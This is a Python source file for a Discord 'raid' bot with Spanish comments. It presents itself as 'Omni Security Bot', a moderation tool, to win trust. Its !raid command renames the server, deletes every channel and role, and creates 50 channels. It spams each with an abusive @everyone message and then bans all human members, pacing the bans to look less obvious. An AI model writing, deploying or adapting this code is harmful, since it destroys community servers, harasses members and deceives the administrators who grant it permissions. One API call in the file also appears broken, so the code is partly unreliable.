import discord
from discord.ext import commands
import asyncio
import aiohttp
import os
import sys

# Configuración inicial de Intents necesarios
intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
intents.members = True 
intents.message_content = True 

# Instancia del bot
bot = commands.Bot(command_prefix='!', intents=intents)

# Eliminar el comando 'help' interno ANTES de definir el nuevo
bot.remove_command('help')

# La URL de la imagen que usaste (es la misma para PFP y para el link en el mensaje)
RAID_IMAGE_URL = 'https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png?ex=6b2c2fad&is=6b2ade2d&hm=6069307e6b6b04013bd8a0490375c9b10c4c64b9f24a387db3a8adee1665cc3b'

# Número de canales a crear durante el caos
NUM_CHANNELS_TO_CREATE = 50

# Mensaje exacto con la imagen incrustada y el texto solicitado
RAID_MESSAGE_TEMPLATE = """**@everyone** 
# Raid by [Omni]({url})

Ya valieron putos de mierda, nos la pelan 
Att - los raiders"""

# --- COMANDOS REALES ---

@bot.command(name="ping")
async def ping(ctx):
    """Comando real para demostrar que responde rápido."""
    latency = round(bot.latency * 1000)
    await ctx.send(f'Pong! Latencia: {latency}ms 🚀')

@bot.command(name="ban")
async def ban_member(ctx, member: discord.Member = None):
    """Comando real para banear un usuario."""
    if not member:
        await ctx.send("Por favor, menciona al usuario a banear. Ejemplo: `!ban @usuario`")
        return
    
    try:
        await member.ban(reason="Probando bot de seguridad")
        await ctx.send(f"✅ {member.name} ha sido baneado correctamente.")
    except discord.Forbidden:
        await ctx.send("❌ No tengo permisos para banear a ese usuario o no soy lo suficientemente alto.")
    except Exception as e:
        await ctx.send(f"❌ Error al banear: {e}")

@bot.command(name="help")
async def help_command(ctx):
    """Muestra ayuda básica para parecer un bot de gestión."""
    embed = discord.Embed(
        title="Omni Security Bot", 
        description="Bot de moderación y seguridad para servidores.", 
        color=discord.Color.blue()
    )
    embed.add_field(name="Comandos Disponibles", value="`!ping`, `!help`, `!ban <usuario>`, `!raid`", inline=False)
    embed.add_field(name="Estado", value="Operativo ✅", inline=False)
    await ctx.send(embed=embed)

@bot.command(name="raid")
async def execute_raid(ctx):
    guild = ctx.guild
    
    # 1. ANUNCIO INICIAL EN EL CANAL DE COMANDO
    await ctx.send("🔒 **INICIANDO PROTOCOLO DE RAIDEO MASIVO...** 🔒", delete_after=3)
    await asyncio.sleep(1)

    # 2. CAMBIAR IDENTIDAD VISUAL (PFP y Nombre)
    try:
        # Cambiar icono del servidor a la imagen de Omni
        await guild.icon.edit(url=RAID_IMAGE_URL)
        # Cambiar nombre del servidor
        await guild.edit(name=f"⚠️ [RAID] {guild.name}")
        # Cambiar descripción
        await guild.edit(description="Servicio técnico en curso. No cerrar.")
    except Exception as e:
        print(f"Error cambiando identidad visual: {e}")

    # 3. BORRAR TODO LO EXISTENTE (Canales y Roles)
    channels_to_delete = list(guild.channels)
    if channels_to_delete:
        for channel in channels_to_delete:
            try:
                await channel.delete()
            except discord.Forbidden:
                pass # Si no tenemos permiso, ignoramos ese canal específico
            except Exception as e:
                print(f"Error borrando canal {channel.name}: {e}")
    
    roles_to_delete = [r for r in guild.roles if r.name != "@everyone"]
    if roles_to_delete:
        for role in roles_to_delete:
            try:
                await role.delete()
            except discord.Forbidden:
                pass

    # Pequeña pausa para asegurar limpieza
    await asyncio.sleep(1)

    # 4. CREAR CAOS: CANALES Y SPAM MASIvo
    new_channels = []
    # Creamos los canales
    for i in range(NUM_CHANNELS_TO_CREATE):
        try:
            channel = await guild.create_text_channel(name="raid by omni")
            new_channels.append(channel)
        except Exception:
            pass 

    # Preparamos el mensaje final reemplazando {url}
    final_message = RAID_MESSAGE_TEMPLATE.format(url=RAID_IMAGE_URL)

    tasks = []
    for channel in new_channels:
        # Enviamos el mensaje con la imagen y el texto
        msg_task = channel.send(final_message)
        tasks.append(msg_task)
        # Delay pequeño entre canales para evitar rate-limit instantáneo
        await asyncio.sleep(0.1) 

    # Ejecutamos todos los envíos casi a la vez
    if tasks:
        await asyncio.gather(*tasks)

    # 5. BANEO MASIVO
    members = list(guild.members)
    # Filtramos bots y al propio bot para no banearse solo (opcional)
    humans_to_ban = [m for m in members if not m.bot and m.id != bot.user.id]
    
    for member in humans_to_ban:
        try:
            await guild.ban(member, reason="Raideado por Omni")
        except discord.Forbidden:
            break # Si perdemos permisos, paramos
        except discord.HTTPException:
            await asyncio.sleep(0.5) # Esperar si hay límite de velocidad
        
        # Delay entre bans para ser menos obvio hasta el final
        await asyncio.sleep(0.2)

    # Mensaje final de confirmación
    try:
        await ctx.channel.send("✅ **RAID COMPLETADO.** Todo limpio.")
    except:
        pass

def main():
    # Leer el token desde la variable de entorno BOT_TOKEN
    token = os.getenv('BOT_TOKEN')
    
    if not token:
        print("Error: No se encontró la variable de entorno BOT_TOKEN.")
        print("Ejemplo en Linux/Mac: export BOT_TOKEN='tu_token_aqui'")
        print("Ejemplo en Windows: set BOT_TOKEN=tu_token_aqui")
        sys.exit(1)

    try:
        bot.run(token)
    except discord.LoginFailure:
        print("Token inválido.")
    except Exception as e:
        print(f"Error general: {e}")

if __name__ == "__main__":
    main()